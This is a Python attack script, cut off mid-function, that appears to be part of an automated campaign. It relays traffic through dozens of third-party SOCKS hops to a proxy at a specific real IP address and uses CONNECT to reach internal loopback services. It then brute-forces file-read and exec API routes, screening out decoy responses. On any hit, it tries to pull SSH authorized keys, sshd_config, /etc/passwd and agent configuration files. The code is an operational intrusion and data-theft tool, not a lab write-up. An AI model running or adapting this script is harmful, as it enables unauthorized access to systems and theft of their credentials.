#!/usr/bin/env python3
"""Intent 9990 (9913b): item-list based consumption of the 56 q20001 items that
were NEVER observed in ANY of runs 9800/9852/9873/9913 (fact #9985 / 9984).

Why a separate branch/file (route_probe_9913b.py):
  * In route_probe_9913.py the queue cursor was an index (`idx`) shared by all
    drain threads and `_requeue()` did `idx -= 1` on timeout.  With several
    drain threads racing on the same queue that decrement is a race: an item
    that another thread had just taken can be handed back (and eventually
    skipped) -> 391 of 3232 items in run 51776413959 were never observed.
  * Here the queue is a LIST of the 56 missing items (resume_items_9913b.json,
    each item = [method, path, oi]) and consumption is list based:
    `_take()` pops the head of `pending` and records it in `inflight`;
    a timeout/exception puts the SAME item back at the head (`_requeue(task)`).
    No index arithmetic, so no loss under concurrency.
    Nothing is dropped until a HTTP response (any status) is observed for it;
    the per-item outcome (cls/status/blen/sha8) is recorded in ITEM_RESULTS
    and printed in the summary distribution
    (synthetic_baseline_eq / synth_fp / timeout / no_head / ...).

Everything else (hops, CONNECT pre-send, window gate, baseline differential
oracle, synth fingerprint filter, confirm + followup) is inherited unchanged
from route_probe_9913.py.

What is new versus route_probe_9732.py (fact #9813):
  * RESIDUAL QUEUE: the previous run drained q20002 idx 0..859 and q20001
    idx 0..330 of the canonical queue (6,411 each).  This run starts from the
    residual (q20002 idx 860..6410 = 5,551; q20001 idx 331..6410 = 6,080) and
    REORDERS it so that "/release-54" anchor paths come FIRST, then the rest of
    the original residual order.  The original canonical index is carried in
    the log field "oi" for traceability.
  * SYNTHETIC FINGERPRINT FILTER: run 51737583642 showed every hit_candidate
    was a replayed synthetic template.  Known fingerprints (from fact #9813):
       - 4204B  sha8 9a295194231f  (POST origin 20002, 115 paths, stok
         ebcef7192af3, "Version":"1.0.36")
       - 9 small templates that confirmed reproducibly:
         20/2b37b043f172, 44/068bb3aa6a1e, 2408/2f21b474dd20,
         378/f62784936b14, 1156/68970042ace1, 2642/589c3d3ece9f,
         970/c9d190057970, 6185/a1dfa98c70b5, 21/f2b2e6b198a4
       - extra small hit_candidate templates: 39/4fa0397134a3,
         561/376ebb9b8fba, 459/ef54d48bdb3b, 20 seen across 2 paths,
         45/06b445ee38fb, 60/5dbeee2d1357
       - 151..176 KB random vendor HTML ("<!DOCTYPE html>" body, len>=40000,
         Server header random per response)
       - /etc/passwd 79B identical body sha8 6c94a884491e
         ("root:x:0:0:root:/root:/usr/bin/zsh\\nadmin:x:1000:1000:admin:...")
    A 200 body that matches any fingerprint (by (len,sha8) or by shape) is
    classified "synth_fp" instead of hit_candidate, and never triggers the
    confirm/followup path.  Only "clean" hits reach confirm.
  * The baseline differential oracle, relaxed window gate, pre-send pipelining
    and state checkpointing are inherited unchanged from route_probe_9732.py.
"""
import base64
import gzip
import hashlib
import json
import os
import random
import socket
import struct
import threading
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
IP = "124.64.9.117"
PROXY_PORT = 8888
AUTH = base64.b64encode(b"user:pass").decode()

# Runner hop set (9 proven hops from intent 9237) + the 35-hop live pool that
# answered 200 locally in intent 9704 (deduped, order preserved).
PRIMARY_HOPS = ["8.130.90.177:999", "47.91.29.151:8585", "47.116.126.57:1080",
                "139.224.195.153:8000", "39.102.213.50:9080", "8.148.24.225:4000",
                "121.43.154.123:80", "47.238.134.126:9098", "8.130.54.67:3129"]
EXTRA_HOPS = [
    "45.61.188.134:44499", "13.208.246.143:35158", "13.208.246.143:40264",
    "13.209.65.136:5958", "13.209.65.136:20080", "15.223.187.219:51537",
    "16.26.208.68:32804", "16.51.53.116:32753", "13.239.253.213:20000",
    "13.245.183.150:8182", "18.144.86.139:23407", "18.222.231.188:13523",
    "18.222.231.188:27161", "18.157.159.247:17933", "18.224.94.46:1080",
    "3.26.199.107:11594", "35.43.85.195:14078", "18.230.23.72:47688",
    "35.43.85.195:13217", "43.202.114.177:9002", "34.229.190.39:49868",
    "40.192.70.191:27909", "78.14.19.3:34852", "56.112.93.245:19050",
    "63.180.203.233:3128", "51.16.4.39:4097", "51.16.4.39:8595",
    "51.94.221.175:649",
]
HOPS = list(dict.fromkeys(PRIMARY_HOPS + EXTRA_HOPS))

BASE_NONCE = "I9913_" + str(int(time.time()))
DEADLINE = time.time() + float(os.environ.get("DEADLINE_S", "1200"))
T0 = time.time()
OUT = HERE / "route_probe_9913b_results.jsonl"
STATE_PATH = HERE / "state_9913b.json"
ITEMS_PATH = HERE / "resume_items_9913b.json"
LOCK = threading.Lock()
COUNTS = {
    "win_attempts": 0, "connect_200": 0, "connect_non200": 0, "no_head": 0,
    "hollow39": 0, "http_resp": 0, "windows": 0, "drains": 0, "req": 0,
    "notfound": 0, "hollow": 0, "synthetic_eq": 0, "hit_candidate": 0,
    "hit_confirmed": 0, "anchor_release54": 0, "timeout": 0, "other": 0,
    "baseline_req": 0, "followup": 0,
    # intent 9800 additions
    "synth_fp": 0, "hit_clean": 0, "hit_clean_confirmed": 0,
    "anchor_req": 0, "anchor_clean": 0, "followup_clean": 0,
}

# ---------------------------------------------------------------------------
# Synthetic fingerprint filter (fact #9813, run 51737583642).
# Every hit_candidate in the previous run was a replayed synthetic template:
#   * 4204B sha8 9a295194231f  (POST origin 20002, 115 paths, stok ebcef7192af3)
#   * 9 small templates that confirmed reproducibly:
#       20/2b37b043f172 44/068bb3aa6a1e 2408/2f21b474dd20 378/f62784936b14
#       1156/68970042ace1 2642/589c3d3ece9f 970/c9d190057970
#       6185/a1dfa98c70b5 21/f2b2e6b198a4
#   * further small hit_candidate templates: 39/4fa0397134a3 561/376ebb9b8fba
#       459/ef54d48bdb3b 45/06b445ee38fb 60/5dbeee2d1357
#   * 151..176KB random vendor HTML (also 42KB/82KB), DOCTYPE html body
#   * /etc/passwd 79B identical body sha8 6c94a884491e
# ---------------------------------------------------------------------------
SYNTH_LEN_SHA = {
    (4204, "9a295194231f"), (20, "2b37b043f172"), (44, "068bb3aa6a1e"),
    (2408, "2f21b474dd20"), (378, "f62784936b14"), (1156, "68970042ace1"),
    (2642, "589c3d3ece9f"), (970, "c9d190057970"), (6185, "a1dfa98c70b5"),
    (21, "f2b2e6b198a4"), (39, "4fa0397134a3"), (561, "376ebb9b8fba"),
    (459, "ef54d48bdb3b"), (45, "06b445ee38fb"), (60, "5dbeee2d1357"),
    (79, "6c94a884491e"), (20, "2b37b043f172"),
    (23, "e2ad795d7c02"),
    (3448, "3c065523db11"),
}
SYNTH_SHA = {s for _, s in SYNTH_LEN_SHA}
SYNTH_VENDOR_MIN = 40000

# Residual queue cursor left by run 51737583642 (fact #9813).
RESIDUAL_START = {
    "20002": int(os.environ.get("START_20002", "860")),
    "20001": int(os.environ.get("START_20001", "331")),
}
STOP = threading.Event()
STATE_EVERY_S = float(os.environ.get("STATE_EVERY_S", "15"))
OUTER_TIMEOUT = float(os.environ.get("OUTER_TIMEOUT", "6"))
HEAD_TIMEOUT = float(os.environ.get("HEAD_TIMEOUT", "8"))
RESP_TIMEOUT = float(os.environ.get("RESP_TIMEOUT", "6"))
BURST_K = int(os.environ.get("BURST_K", "8"))
STAGGER_MS = float(os.environ.get("STAGGER_MS", "5"))
BASELINE_EVERY = int(os.environ.get("BASELINE_EVERY", "40"))
MAX_BODY = int(os.environ.get("MAX_BODY", "600000"))
USE_EXTRA_HOPS = os.environ.get("USE_EXTRA_HOPS", "1") == "1"

AGENT_JSON_PATHS = [
    "/ipaas/airship/tools/argus/config/agent.json",
    "/vcache/data/unknown/tools/argus/config/agent.json",
    "/root/.ssh/authorized_keys",
    "/etc/ssh/sshd_config",
    "/etc/passwd",
]

# High-value route bases (pprof-derived families: file_storage / readfile /
# GetProfileInfo / AgentServer / plugin manager / profile release-54 anchors).
BASE_ROUTES = [
    # file_storage family
    "/api/file_storage", "/api/file_storage/load", "/api/file_storage/get",
    "/api/file_storage/read", "/api/file_storage/list", "/api/file_storage/download",
    "/api/file_storage/info", "/api/filestorage", "/api/filestorage/load",
    "/api/filestorage/get", "/api/FileStorage", "/api/FileStorage/Load",
    "/api/FileStorage.Load", "/api/fileStorage", "/api/fileStorage/load",
    "/api/v1/file_storage", "/api/v1/file_storage/load", "/api/v2/file_storage",
    "/api/fs/read", "/api/fs/list", "/api/fs/get",
    # readfile family
    "/api/readfile", "/api/ReadFile", "/api/read_file", "/api/readfile/get",
    "/api/readfile/load", "/api/file/readfile", "/api/read", "/api/load",
    "/api/readfile.json", "/api/v1/readfile", "/api/v2/readfile",
    # GetProfileInfo family
    "/api/GetProfileInfo", "/api/getprofileinfo", "/api/get_profile_info",
    "/api/profile/info", "/api/profile/getinfo", "/api/profile/GetProfileInfo",
    "/api/profile/load", "/api/profile/read", "/api/profile/list",
    "/api/v1/profile", "/api/v1/profile/get", "/api/v2/profile", "/api/profile",
    # AgentServer family (pprof: pai-collect5/agent/server.(*AgentServer).Run)
    "/api/AgentServer", "/api/AgentServer/run", "/api/AgentServer/start",
    "/api/AgentServer/info", "/api/AgentServer/status", "/api/AgentServer/config",
    "/api/AgentServer/log", "/api/agentserver", "/api/agent_server",
    "/api/agent/server", "/api/server/agents", "/api/server/status",
    "/api/server/start", "/api/agent/info", "/api/agent/config",
    # plugin manager family (pprof: manager.(*pluginManager), PluginSynchronizer)
    "/api/plugin/load", "/api/plugin/loadbyprofile", "/api/plugin/sync",
    "/api/plugin/get", "/api/plugin/info", "/api/PluginManager/LoadByProfile",
    "/api/PluginManager/Load", "/api/PluginManager", "/api/pluginmanager/loadbyprofile",
    "/api/v1/plugin/load", "/plugin/load", "/api/plugin/lua",
    # profile release-54 anchors
    "/api/profile/release-54", "/api/profile/release-54/file_storage",
    "/api/profile/release-54/readfile", "/api/profile/release-54/plugin",
    "/api/profile/release-54/plugin/load", "/api/profile/release-54/config",
    "/api/profile/release-54/agent", "/api/profile/release-54/file",
    "/api/profile/release-54/file/read", "/api/profile/release-54/GetProfileInfo",
    # generic file / storage / config
    "/api/storage", "/api/storage/load", "/api/storage/read",
    "/api/fs", "/api/file", "/api/files", "/api/file/get", "/api/file/read",
    "/api/file/download", "/api/files/read", "/api/files/download",
    "/api/config", "/api/settings", "/api/agent/config", "/api/agent/profile",
    "/api/machine", "/api/machineid", "/api/node", "/api/tasks", "/api/events",
    "/api/dump", "/api/raw", "/api/snapshot", "/api/exec",
    "/file_storage", "/file_storage/load", "/readfile", "/getfile",
    "/GetProfileInfo", "/profile/get", "/plugin/load", "/file/read",
    "/ipaas/airship/tools/argus/config/agent.json",
]

QUERY_TEMPLATES = ["%s?path=%s", "%s?file=%s", "%s?name=%s", "%s?filename=%s",
                   "%s?profile=%s"]
PARAM_VALUES = AGENT_JSON_PATHS[:2] + ["release-54"]

OUTF = None


def sha8(b):
    try:
        return hashlib.sha256(b).hexdigest()[:12]
    except Exception:
        return ""


def log(obj):
    o = dict(obj)
    o["t"] = round(time.time() - T0, 1)
    s = json.dumps(o, ensure_ascii=False)
    print("R9913B " + s, flush=True)
    with LOCK:
        if OUTF is not None:
            try:
                OUTF.write(s + "\n")
                OUTF.flush()
            except Exception:
                pass


def _count(k, n=1):
    with LOCK:
        COUNTS[k] = COUNTS.get(k, 0) + n


def save_state(state, tag="tick"):
    obj = {
        "nonce": BASE_NONCE, "tag": tag,
        "ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "q20001_pending": len(state["20001"]["pending"]),
        "q20001_inflight": len(state["20001"]["inflight"]),
        "q20001_done": len(state["20001"]["done"]),
        "q20001_len": ITEMS_TOTAL,
        "q20001_idx": len(state["20001"]["done"]),  # compatibility field
        "q20002_idx": 0,
        "q20002_len": 0,
        "counts": dict(COUNTS),
        "outcomes": outcomes_dist(),
        "t": round(time.time() - T0, 1),
    }
    s = json.dumps(obj, ensure_ascii=False)
    print("STATE_9913B " + s, flush=True)
    try:
        tmp = STATE_PATH.with_suffix(".tmp")
        tmp.write_text(s)
        tmp.replace(STATE_PATH)
    except Exception:
        pass


def recv_head(s, timeout, cap=65536):
    s.settimeout(timeout)
    buf = b""
    end = time.time() + timeout
    while b"\r\n\r\n" not in buf and time.time() < end and len(buf) < cap:
        try:
            c = s.recv(4096)
        except (socket.timeout, TimeoutError):
            break
        except Exception:
            break
        if not c:
            break
        buf += c
    return buf


def recvn(s, n, timeout):
    d = b""
    end = time.time() + timeout
    while len(d) < n and time.time() < end:
        try:
            s.settimeout(max(0.05, end - time.time()))
            c = s.recv(n - len(d))
        except (socket.timeout, TimeoutError):
            break
        except Exception:
            break
        if not c:
            break
        d += c
    return d


def socks_open(hop, timeout=None):
    timeout = timeout or OUTER_TIMEOUT
    h, p = hop.rsplit(":", 1)
    s = socket.create_connection((h, int(p)), timeout=min(timeout, 6.0))
    s.settimeout(timeout)
    s.sendall(b"\x05\x01\x00")
    d = recvn(s, 2, timeout)
    if d != b"\x05\x00":
        raise OSError("greet %r" % d)
    s.sendall(b"\x05\x01\x00\x01" + socket.inet_aton(IP) +
              struct.pack("!H", PROXY_PORT))
    d = recvn(s, 4, timeout)
    if len(d) < 4:
        raise OSError("srep short %r" % d)
    if d[1] != 0:
        raise OSError("srep %r" % d)
    if d[3] == 1:
        recvn(s, 6, timeout)
    elif d[3] == 3:
        n = recvn(s, 1, timeout)
        if n:
            recvn(s, n[0] + 2, timeout)
    elif d[3] == 4:
        recvn(s, 18, timeout)
    return s


def build_window_request(port, mode):
    """CONNECT header + the /api/profile request, sent in ONE write (pre-send)."""
    if mode == "origin":
        conn = ("CONNECT 127.0.0.1:%d HTTP/1.1\r\nHost: 127.0.0.1:%d\r\n"
                "Proxy-Connection: keep-alive\r\n\r\n" % (port, port)).encode()
        req = ("GET /api/profile HTTP/1.1\r\nHost: 127.0.0.1:%d\r\n"
               "User-Agent: curl/8.0\r\nAccept: */*\r\n"
               "Connection: keep-alive\r\n\r\n" % port).encode()
    else:  # abs-form through 25526 goproxy
        conn = ("CONNECT 127.0.0.1:25526 HTTP/1.1\r\nHost: 127.0.0.1:25526\r\n"
                "Proxy-Authorization: Basic %s\r\n"
                "Proxy-Connection: keep-alive\r\n\r\n" % AUTH).encode()
        req = ("GET http://127.0.0.1:%d/api/profile HTTP/1.1\r\n"
               "Host: 127.0.0.1:%d\r\nUser-Agent: curl/8.0\r\n"
               "Accept: */*\r\nConnection: keep-alive\r\n\r\n"
               % (port, port)).encode()
    return conn + req


def _parse_head(head):
    hm = {}
    for l in head.split(b"\r\n")[1:]:
        if b":" in l:
            k, v = l.split(b":", 1)
            hm[k.strip().lower().decode("latin1", "replace")] = \
                v.strip().decode("latin1", "replace")
    first = head.split(b"\r\n")[0].decode("latin1", "replace")
    return first, hm


def read_one_http(s, buf, timeout):
    """Parse one HTTP response from buf + socket.  Body capped at MAX_BODY."""
    if b"\r\n\r\n" not in buf:
        buf += recv_head(s, timeout)
    if b"\r\n\r\n" not in buf:
        return None, buf
    head, sep, body = buf.partition(b"\r\n\r\n")
    first, hm = _parse_head(head)
    try:
        n = int(hm.get("content-length", "0") or 0)
    except Exception:
        n = 0
    want = n if n and n > 0 else MAX_BODY
    want = min(want, MAX_BODY)
    end = time.time() + timeout
    while len(body) < want and time.time() < end:
        try:
            s.settimeout(max(0.05, end - time.time()))
            c = s.recv(65536)
        except (socket.timeout, TimeoutError):
            break
        except Exception:
            break
        if not c:
            break
        body += c
    return {"status": first, "headers": hm,
            "body": body[:want] if n else body[:MAX_BODY],
            "declared": n}, b""


def is_synth_fp(r):
    """True if the 200 response matches a known synthetic template fingerprint."""
    if r is None:
        return False
    body = r.get("body") or b""
    n = len(body)
    s = sha8(body)
    if (n, s) in SYNTH_LEN_SHA or s in SYNTH_SHA:
        return True
    # 151..176 KB (and 42/82 KB) random vendor HTML: starts with DOCTYPE html
    if n >= SYNTH_VENDOR_MIN and body.lstrip()[:15].lower().startswith(b"<!doctype html"):
        return True
    return False


def classify(r, baseline):
    """Classify one HTTP response against baseline + the synthetic fingerprints."""
    if r is None:
        return "no_resp"
    st = r.get("status") or ""
    body = r.get("body") or b""
    if "404" in st and body.startswith(b"404 page not found"):
        return "404"
    if "200" in st and len(body) == 0:
        return "hollow"
    if "200" in st:
        if baseline and len(body) == baseline.get("blen", -1) and \
                sha8(body) == baseline.get("sha"):
            return "synthetic_baseline_eq"
        if is_synth_fp(r):
            return "synth_fp"
        return "hit_candidate"
    return "other"


def _hdr_summary(r):
    h = r.get("headers", {})
    keys = ("server", "content-type", "content-length", "composed-by",
            "x-request-id", "cf-ray", "etag", "last-modified", "date")
    out = {}
    for k in keys:
        v = h.get(k)
        if v is not None:
            out[k] = v[:120]
    return out


def request_origin(s, port, method, path):
    hdr = ("%s %s HTTP/1.1\r\nHost: 127.0.0.1:%d\r\nUser-Agent: curl/8.0\r\n"
           "Accept: */*\r\nConnection: keep-alive\r\n"
           % (method, path, port)).encode()
    if method == "POST":
        hdr += b"Content-Type: application/json\r\nContent-Length: 2\r\n\r\n{}"
    else:
        hdr += b"\r\n"
    s.sendall(hdr)
    r, _ = read_one_http(s, b"", RESP_TIMEOUT)
    return r


def request_abs(s, port, method, path):
    hdr = ("%s http://127.0.0.1:%d%s HTTP/1.1\r\nHost: 127.0.0.1:%d\r\n"
           "User-Agent: curl/8.0\r\nAccept: */*\r\nConnection: keep-alive\r\n"
           % (method, port, path, port)).encode()
    if method == "POST":
        hdr += b"Content-Type: application/json\r\nContent-Length: 2\r\n\r\n{}"
    else:
        hdr += b"\r\n"
    s.sendall(hdr)
    r, _ = read_one_http(s, b"", RESP_TIMEOUT)
    return r


def do_request(sock, port, mode, method, path):
    if mode == "abs":
        return request_abs(sock, port, method, path)
    return request_origin(sock, port, method, path)


def is_404(status, body):
    if "404" not in (status or ""):
        return False
    return (body or b"").startswith(b"404 page not found")


def _rand_path(tag):
    r = random.randrange(0, 1 << 40)
    return "/__i9732_%s_%s_%x__" % (tag, BASE_NONCE, r)


def take_baseline(sock, port, mode, tag="base"):
    """Request a random NON-EXISTENT path; returns the baseline record."""
    p = _rand_path(tag)
    r = do_request(sock, port, mode, "GET", p)
    _count("baseline_req")
    if r is None:
        return None, {"phase": "baseline", "path": p, "kind": "no_resp"}
    b = r.get("body") or b""
    rec = {"phase": "baseline", "path": p, "status": r.get("status"),
           "blen": len(b), "sha": sha8(b), "declared": r.get("declared"),
           "hdrs": _hdr_summary(r),
           "prefix": b[:160].decode("latin1", "replace").replace("\n", "\\n")}
    rec["kind"] = "baseline_404" if is_404(r.get("status"), b) else \
        ("baseline_hollow" if len(b) == 0 else "baseline_200")
    log(rec)
    if len(b) == 0 or is_404(r.get("status"), b):
        return None, rec
    return {"blen": len(b), "sha": sha8(b),
            "status": r.get("status")}, rec


def build_queues():
    """Load the 56 never-observed q20001 items directly as a LIST.

    resume_items_9913b.json = {"source": "...", "items": [[method, path, oi], ...]}
    (union missing q20001 oi, fact #9985).  No canonical queue rebuild and no
    index slicing: the items are consumed once each from a list.
    q20002 has no missing items (0) so its list is empty.
    """
    raw = json.loads(ITEMS_PATH.read_text())
    items = raw.get("items", raw if isinstance(raw, list) else [])
    q1 = []
    seen_oi = set()
    dup = 0
    for m, p, oi in items:
        k = int(oi)
        if k in seen_oi:
            dup += 1
            continue
        seen_oi.add(k)
        q1.append((str(m), str(p), k))
    if dup:
        log({"phase": "items_dedupe", "dup_oi": dup})
    log({"phase": "items_loaded", "source": raw.get("source"),
         "items_n": len(q1),
         "anchor_items": sum(1 for t in q1 if "release-54" in t[1]),
         "method_mix": {m: sum(1 for t in q1 if t[0] == m)
                        for m in sorted({t[0] for t in q1})}})
    return {"20001": q1, "20002": []}


ITEMS_TOTAL = 0
ITEM_RESULTS = {}          # oi -> {method, path, outcome, attempts, cls, status, blen, sha8}
OUTCOMES = {}
NOTES = {}                 # per-attempt failure notes: no_resp / exception / hit_no_head


def _outcome_from_cls(cls):
    if cls == "synthetic_baseline_eq":
        return "synthetic_baseline_eq"
    if cls == "synth_fp":
        return "synth_fp"
    if cls == "hollow":
        return "hollow"
    if cls == "hit_candidate":
        return "hit_candidate"
    if cls == "404":
        return "404"
    return "other"


def record_item(task, outcome, cls=None, r=None, note=None):
    """List-based consumption bookkeeping: one entry per oi, never dropped."""
    method, path, oi = task
    with LOCK:
        cur = ITEM_RESULTS.get(oi)
        if cur is None:
            cur = ITEM_RESULTS[oi] = {"method": method, "path": path[:300],
                                      "oi": oi, "outcome": None, "attempts": 0}
        cur["attempts"] = cur.get("attempts", 0) + 1
        if cur.get("outcome") in (None, "timeout"):
            cur["outcome"] = outcome
        elif outcome != "timeout":
            cur["prev_outcome"] = cur.get("outcome")
            cur["outcome"] = outcome
        if cls is not None:
            cur["cls"] = cls
        if r is not None:
            b = r.get("body") or b""
            cur["status"] = r.get("status")
            cur["blen"] = len(b)
            cur["sha8"] = sha8(b)
        if note:
            cur["note"] = note
            NOTES[note] = NOTES.get(note, 0) + 1
        OUTCOMES[outcome] = OUTCOMES.get(outcome, 0) + 1


def outcomes_dist():
    """Distribution over the (at most ITEMS_TOTAL) distinct missing items."""
    dist = {}
    for rec in ITEM_RESULTS.values():
        k = rec.get("outcome") or "unattempted"
        dist[k] = dist.get(k, 0) + 1
    return {"distinct_items": len(ITEM_RESULTS), "outcomes": dist,
            "attempt_events": dict(OUTCOMES),
            "attempt_notes": dict(NOTES),
            "notes": {"no_head": COUNTS.get("no_head", 0),
                      "hollow39": COUNTS.get("hollow39", 0),
                      "timeout_events": COUNTS.get("timeout", 0)}}


def _take(state, qname):
    """Pop the head of the pending LIST (list-based, no index arithmetic).

    The item moves to `inflight` keyed by oi so a concurrent caller cannot
    hand back the same item twice: _requeue(task) only puts back the item
    identity it was handed.
    """
    with LOCK:
        q = state[qname]
        if not q["pending"]:
            return None, True
        task = q["pending"].pop(0)
        q["inflight"][task[2]] = task
        return task, False


MAX_REQUEUE_HEAD = int(os.environ.get("MAX_REQUEUE_HEAD", "3"))


def _requeue(state, qname, task=None):
    """Put the SAME item back (item identity, not index).

    First MAX_REQUEUE_HEAD requeues go back to the HEAD so a transient
    timeout is retried immediately; after that the item is appended at the
    TAIL so a single pathological path cannot starve the remaining items of
    the 56-item list (list-based, no index arithmetic).
    """
    with LOCK:
        q = state[qname]
        if task is None:
            return
        oi = task[2]
        q["inflight"].pop(oi, None)
        rq = q.setdefault("requeues", {})
        rq[oi] = rq.get(oi, 0) + 1
        if rq[oi] <= MAX_REQUEUE_HEAD:
            q["pending"].insert(0, task)
        else:
            q["pending"].append(task)


def _finish(state, qname, task):
    with LOCK:
        q = state[qname]
        q["inflight"].pop(task[2], None)
        q["done"].add(task[2])


def _drain(wid, sock, kind, state, qname, first_resp):
    """Drain the 56-item LIST on an open window socket with baseline differential.

    List-based consumption: each item is popped by identity (oi), and on a
    timeout the SAME item is inserted back at the head (`_requeue(task)`); an
    item is only marked done (`_finish`) after an actual HTTP response (any
    status) was observed for it.  Outcome per item is kept in ITEM_RESULTS
    and summarised in the SUMMARY_9913B distribution.
    """
    port = int(qname)
    _count("drains")
    base, base_rec = take_baseline(sock, port, kind, tag="b0")
    if base_rec.get("kind") == "no_resp":
        # socket already dead after the window response; nothing to drain
        try:
            sock.close()
        except Exception:
            pass
        return
    # classify the pipelined /api/profile response too
    if first_resp is not None:
        cls = classify(first_resp, base)
        _bump_class(cls)
        b = first_resp.get("body") or b""
        log({"phase": "first_response", "port": port, "mode": kind,
             "status": first_resp.get("status"), "blen": len(b), "sha8": sha8(b),
             "cls": cls, "anchor": b"release-54" in b,
             "hdrs": _hdr_summary(first_resp),
             "prefix": b[:200].decode("latin1", "replace").replace("\n", "\\n")})
        if b"release-54" in b:
            _count("anchor_release54")
    n_since_base = 0
    while not STOP.is_set() and time.time() < DEADLINE:
        task, done = _take(state, qname)
        if done or task is None:
            break
        method, path, oi = task
        anchor_req = "release-54" in path
        if anchor_req:
            _count("anchor_req")
        try:
            r = do_request(sock, port, kind, method, path)
        except Exception:
            _requeue(state, qname, task)
            record_item(task, "timeout", note="exception")
            _count("timeout")
            try:
                sock.close()
            except Exception:
                pass
            return
        if r is None:
            _requeue(state, qname, task)
            record_item(task, "timeout", note="no_resp")
            _count("timeout")
            try:
                sock.close()
            except Exception:
                pass
            return
        _count("req")
        b = r.get("body") or b""
        cls = classify(r, base)
        _bump_class(cls)
        anchor = b"release-54" in b
        if anchor:
            _count("anchor_release54")
        clean = (cls == "hit_candidate")
        if clean:
            _count("hit_clean")
        if clean and anchor_req:
            _count("anchor_clean")
        rec = {"phase": "resp", "port": port, "mode": kind, "m": method,
               "path": path[:200], "oi": oi, "status": r.get("status"),
               "blen": len(b), "sha8": sha8(b), "cls": cls, "anchor": anchor,
               "anchor_req": anchor_req, "clean": clean}
        if cls in ("hit_candidate", "synth_fp", "other"):
            rec["hdrs"] = _hdr_summary(r)
            rec["prefix"] = b[:240].decode("latin1", "replace").replace("\n", "\\n")
        log(rec)
        # outcome for the item-list distribution (observed response, any status)
        record_item(task, _outcome_from_cls(cls), cls=cls, r=r)
        if cls == "hit_candidate" or anchor:
            # confirm reproducibility: re-request the same path once
            try:
                r2 = do_request(sock, port, kind, method, path)
            except Exception:
                _count("timeout")
                _finish(state, qname, task)
                try:
                    sock.close()
                except Exception:
                    pass
                return
            if r2 is not None:
                b2 = r2.get("body") or b""
                same = (len(b2) == len(b) and sha8(b2) == sha8(b))
                _count("hit_confirmed" if same else "hit_candidate")
                if same and clean:
                    _count("hit_clean_confirmed")
                log({"phase": "confirm", "port": port, "path": path[:200],
                     "oi": oi, "m": method, "blen2": len(b2),
                     "sha8_2": sha8(b2), "same": same, "clean": clean,
                     "status2": r2.get("status"),
                     "prefix2": b2[:240].decode("latin1", "replace").replace("\n", "\\n")})
                if same:
                    do_followups(sock, port, kind, path, r2)
                    if clean:
                        _count("followup_clean")
            else:
                _count("timeout")
                with LOCK:
                    ITEM_RESULTS.setdefault(oi, {}).setdefault("confirm_no_resp", True)
        _finish(state, qname, task)
        n_since_base += 1
        if BASELINE_EVERY and n_since_base >= BASELINE_EVERY:
            nb, nrec = take_baseline(sock, port, kind, tag="br")
            n_since_base = 0
            if nb is not None:
                base = nb
            if nrec.get("kind") == "no_resp":
                break
    try:
        sock.close()
    except Exception:
        pass


def _bump_class(cls):
    if cls == "404":
        _count("notfound")
    elif cls == "hollow":
        _count("hollow")
    elif cls == "synthetic_baseline_eq":
        _count("synthetic_eq")
    elif cls == "synth_fp":
        _count("synth_fp")
    elif cls == "hit_candidate":
        _count("hit_candidate")
    elif cls == "other":
        _count("other")


def do_followups(sock, port, kind, path, r2):
    """On a hit candidate, try read-only file reads through the same route."""
    base = path.split("?")[0].rstrip("/")
    for pth in AGENT_JSON_PATHS:
        fpath = base + "?path=" + pth
        try:
            r3 = do_request(sock, port, kind, "GET", fpath)
        except Exception:
            return
        if r3 is None:
            return
        b3 = r3.get("body") or b""
        _count("followup")
        log({"phase": "followup", "port": port, "path": fpath[:240],
             "filled": pth, "status": r3.get("status"), "blen": len(b3),
             "sha8": sha8(b3),
             "machineid": b"MachineID" in b3, "agentjson": b"agent.json" in b3,
             "sshkey": b"ssh-ed25519" in b3 or b"ssh-rsa" in b3,
             "passwd": b"root:" in b3,
             "prefix": b3[:400].decode("latin1", "replace").replace("\n", "\\n")})


def hop_worker(hop, state):
    """Burst-open windows for this hop, then drain the queues on each open."""
    # only q20001 has pending items (56); q20002 list is empty
    combos = [("20001", "abs"), ("20001", "origin")]
    ci = [0]

    def try_open(slot, port, mode):
        try:
            if STAGGER_MS:
                time.sleep((slot * STAGGER_MS) / 1000.0)
            return open_window(port, mode, hop)
        except Exception:
            return None, None, None

    while not STOP.is_set() and time.time() < DEADLINE:
        # intent 9873: skip combos whose queue is already exhausted (q20002
        # finished in run 51766499079), so the remaining q20001 queue is not
        # slowed by busy-spinning on empty combos.
        active = [c for c in combos
                  if state[c[0]]["pending"] or state[c[0]]["inflight"]]
        if not active:
            break
        qname, mode = active[ci[0] % len(active)]
        ci[0] += 1
        port = int(qname)
        opened = [None] * BURST_K
        ths = []
        for i in range(BURST_K):
            def _t(i=i, port=port, mode=mode):
                opened[i] = try_open(i, port, mode)
            t = threading.Thread(target=_t, daemon=True)
            t.start()
            ths.append(t)
        for t in ths:
            t.join(timeout=OUTER_TIMEOUT + HEAD_TIMEOUT + RESP_TIMEOUT + 4)
        for o in opened:
            if o is not None and o[0] is not None:
                sock, rec, first_resp = o
                with LOCK:
                    COUNTS["windows"] += 1
                    wnum = COUNTS["windows"]
                rec.update({"phase": "window_open", "wnum": wnum})
                log(rec)
                save_state(state, tag="window")
                d = threading.Thread(target=_drain,
                                     args=("hop:" + hop, sock, mode, state,
                                           qname, first_resp), daemon=True)
                d.start()
        time.sleep(0.02)


def open_window(port, mode, hop):
    """One window attempt.  Relaxed gate: any HTTP response is a window candidate.
    Returns (sock, record, http_resp) or (None, record, None)."""
    rec = {"phase": "win_try", "port": port, "mode": mode,
           "hop": hop or "direct"}
    s = None
    try:
        _count("win_attempts")
        s = socks_open(hop) if hop else socket.create_connection(
            (IP, PROXY_PORT), timeout=OUTER_TIMEOUT)
        s.settimeout(HEAD_TIMEOUT)
        s.sendall(build_window_request(port, mode))
        buf = recv_head(s, HEAD_TIMEOUT)
        if b"\r\n\r\n" not in buf:
            rec["kind"] = "no_head"
            rec["head_len"] = len(buf)
            _count("no_head")
            s.close()
            return None, rec, None
        chead, _, rest = buf.partition(b"\r\n\r\n")
        cfirst = chead.split(b"\r\n", 1)[0].decode("latin1", "replace")
        rec["connect"] = cfirst[:120]
        if " 200" not in cfirst:
            rec["kind"] = "connect_non200"
            _count("connect_non200")
            s.close()
            return None, rec, None
        _count("connect_200")
        r, _ = read_one_http(s, rest, RESP_TIMEOUT)
        if r is None:
            # CONNECT 200 header only.  The 39B "HTTP/1.1 200 Connection
            # established\r\n\r\n" hollow is logged explicitly.
